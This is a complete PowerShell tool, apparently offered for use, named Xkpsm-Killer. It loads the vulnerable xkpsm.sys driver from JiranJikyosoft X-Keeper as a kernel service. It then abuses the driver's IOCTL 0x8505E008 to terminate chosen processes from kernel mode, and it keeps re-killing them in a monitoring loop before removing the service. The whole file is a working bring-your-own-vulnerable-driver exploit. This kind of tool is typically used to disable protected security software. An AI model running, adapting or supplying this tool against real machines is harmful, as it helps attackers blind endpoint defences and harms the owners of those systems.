<#
.SYNOPSIS
    BYOVD process killer using xkpsm.sys vulnerable driver
.DESCRIPTION
    PowerShell implementation of Xkpsm-Killer.
    Exploits a vulnerable IOCTL (0x8505E008) in xkpsm.sys to terminate
    processes from kernel mode. The driver is installed as a kernel service,
    started, and then monitored for the target process.

    The xkpsm.sys driver file must be placed in the current directory
    (or specify with -DriverPath).

    Requires Administrator privileges and SeLoadDriverPrivilege.
.PARAMETER ProcessName
    Name(s) of target process(es) (e.g., "notepad.exe" or "notepad").
    Accepts multiple values: -ProcessName notepad.exe,chrome.exe
.PARAMETER ProcessId
    PID(s) of target process(es). Accepts multiple values: -ProcessId 1234,5678
.PARAMETER DriverPath
    Optional full path to xkpsm.sys. Defaults to .\xkpsm.sys in the
    current working directory.
.EXAMPLE
    .\Xkpsm-Killer.ps1 -ProcessName notepad.exe
.EXAMPLE
    .\Xkpsm-Killer.ps1 -ProcessName notepad.exe,chrome.exe
.EXAMPLE
    .\Xkpsm-Killer.ps1 -ProcessId 1234,5678
.EXAMPLE
    .\Xkpsm-Killer.ps1 -ProcessName notepad.exe -ProcessId 1234
.NOTES
    Driver: xkpsm.sys (JiranJikyosoft X-Keeper)
    SHA256: 28c5bb735f9fc38e0ebd366978898f0cfcd455e4ff8bf1a321768b09e01ee84d
#>

param(
    [Parameter(Mandatory = $false)]
    [string[]]$ProcessName,

    [Parameter(Mandatory = $false)]
    [uint32[]]$ProcessId,

    [string]$DriverPath
)

$ErrorActionPreference = "Stop"

# ============================================================================
# Configuration
# ============================================================================
$DriverName   = "xkpsm"
$DriverFile   = "xkpsm.sys"
$DevicePath   = "\\.\xkpsm"
$IoctlCode     = [Convert]::ToUInt32("8505E008", 16)
$SERVICE_ALL_ACCESS = 0xF01FF
$MonitorIntervalMs = 700

# ============================================================================
# Admin check
# ============================================================================
if (-NOT ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Write-Error "This script requires Administrator privileges."
    exit 1
}

# ============================================================================
# Compile Win32 API helpers (DeviceIoControl + CreateFileW)
# ============================================================================
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public static class XkpsmWin32
{
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern IntPtr CreateFileW(
        string lpFileName,
        uint dwDesiredAccess,
        uint dwShareMode,
        IntPtr lpSecurityAttributes,
        uint dwCreationDisposition,
        uint dwFlagsAndAttributes,
        IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool DeviceIoControl(
        IntPtr hDevice,
        uint dwIoControlCode,
        byte[] lpInBuffer,
        uint nInBufferSize,
        byte[] lpOutBuffer,
        uint nOutBufferSize,
        out uint lpBytesReturned,
        IntPtr lpOverlapped);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    public const uint OPEN_EXISTING = 3;
}
'@

# ============================================================================
# Helper: Send the kill IOCTL
# ============================================================================
function Send-KillIoctl {
    param([uint32]$TargetPid)

    $hDevice = [XkpsmWin32]::CreateFileW(
        $DevicePath,
        $SERVICE_ALL_ACCESS,
        0,
        [IntPtr]::Zero,
        [XkpsmWin32]::OPEN_EXISTING,
        0,
        [IntPtr]::Zero
    )

    if ($hDevice -eq [IntPtr]::Zero -or $hDevice.ToInt64() -eq -1) {
        $err = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
        Write-Host "[!] Failed to open device $DevicePath (error $err)"
        return
    }

    try {
        $inBuffer  = [BitConverter]::GetBytes($TargetPid)
        $outBuffer = New-Object byte[] 4
        $bytesReturned = 0

        [XkpsmWin32]::DeviceIoControl(
            $hDevice,
            $IoctlCode,
            $inBuffer,
            [uint32]$inBuffer.Length,
            $outBuffer,
            [uint32]$outBuffer.Length,
            [ref]$bytesReturned,
            [IntPtr]::Zero
        ) | Out-Null
    }
    finally {
        [XkpsmWin32]::CloseHandle($hDevice) | Out-Null
    }
}

# ============================================================================
# Helper: Resolve running processes matching targets
# ============================================================================
function Get-TargetProcesses {
    param([string[]]$Names, [uint32[]]$Pids)
    $result = @()

    if ($Names) {
        foreach ($name in $Names) {
            Get-Process -Name $name -ErrorAction SilentlyContinue | ForEach-Object {
                $result += $_
            }
        }
    }

    if ($Pids) {
        foreach ($id in $Pids) {
            Get-Process -Id $id -ErrorAction SilentlyContinue | ForEach-Object {
                $result += $_
            }
        }
    }

    $result | Select-Object -Unique -Property Id
}

if (-not $ProcessName -and -not $ProcessId) {
    Write-Error "At least one of -ProcessName or -ProcessId must be specified."
    exit 1
}

# ============================================================================
# Resolve driver path
# ============================================================================
if (-not $DriverPath) {
    $DriverPath = Join-Path (Get-Location).Path $DriverFile
}

if (-not (Test-Path $DriverPath)) {
    Write-Error "Driver file not found: $DriverPath"
    Write-Error "Place xkpsm.sys in the current directory, or use -DriverPath to specify its location."
    exit 1
}

# ============================================================================
# Install driver as kernel service
# ============================================================================
Write-Host "[*] Opening Service Control Manager"
Write-Host "[*] Creating service '$DriverName'"
Write-Host "[*] Driver path: $DriverPath"

$existingService = Get-Service -Name $DriverName -ErrorAction SilentlyContinue
if ($existingService) {
    Write-Host "[!] Service '$DriverName' already exists"
} else {
    $createResult = sc.exe create $DriverName type= kernel start= demand binPath= $DriverPath 2>&1
    if ($LASTEXITCODE -ne 0) {
        Write-Error "Failed to create service: $createResult"
        exit 1
    }
}

# ============================================================================
# Start driver
# ============================================================================
Write-Host "[*] Starting driver service"
try {
    Start-Service -Name $DriverName -ErrorAction Stop
    Write-Host "[+] Driver started successfully"
} catch {
    if ($_.Exception.Message -match "already running|1056") {
        Write-Host "[!] Driver already running"
    } else {
        Write-Error "Failed to start service: $_"
        exit 1
    }
}

# ============================================================================
# Monitor and kill loop
# ============================================================================
$NameTargets = if ($ProcessName) { $ProcessName -replace '\.exe$', '' } else { @() }
$PidTargets  = if ($ProcessId) { $ProcessId } else { @() }

$targetDesc = @()
if ($NameTargets) { $targetDesc += "name: $($NameTargets -join ', ')" }
if ($PidTargets)  { $targetDesc += "PID: $($PidTargets -join ', ')" }
Write-Host "[*] Monitoring for $($targetDesc -join '; ') (Press Ctrl+C to stop)"

try {
    while ($true) {
        $procs = Get-TargetProcesses -Names $NameTargets -Pids $PidTargets
        foreach ($proc in $procs) {
            Write-Host "[+] Killing PID $($proc.Id) ($($proc.Name))"
            Send-KillIoctl -TargetPid $proc.Id
        }
        Start-Sleep -Milliseconds $MonitorIntervalMs
    }
} finally {
    # ======================================================================
    # Cleanup: stop service and mark for deletion
    # ======================================================================
    Write-Host "`n[*] Cleaning up..."
    Write-Host "[*] Stopping driver service"
    sc.exe stop $DriverName 2>&1 | Out-Null
    Write-Host "[*] Deleting service"
    $deleteResult = sc.exe delete $DriverName 2>&1
    if ($LASTEXITCODE -eq 0) {
        Write-Host "[+] Service marked for deletion"
    } else {
        Write-Host "[!] Failed to delete service (may require reboot)"
    }
    Write-Host "[+] Done"
}
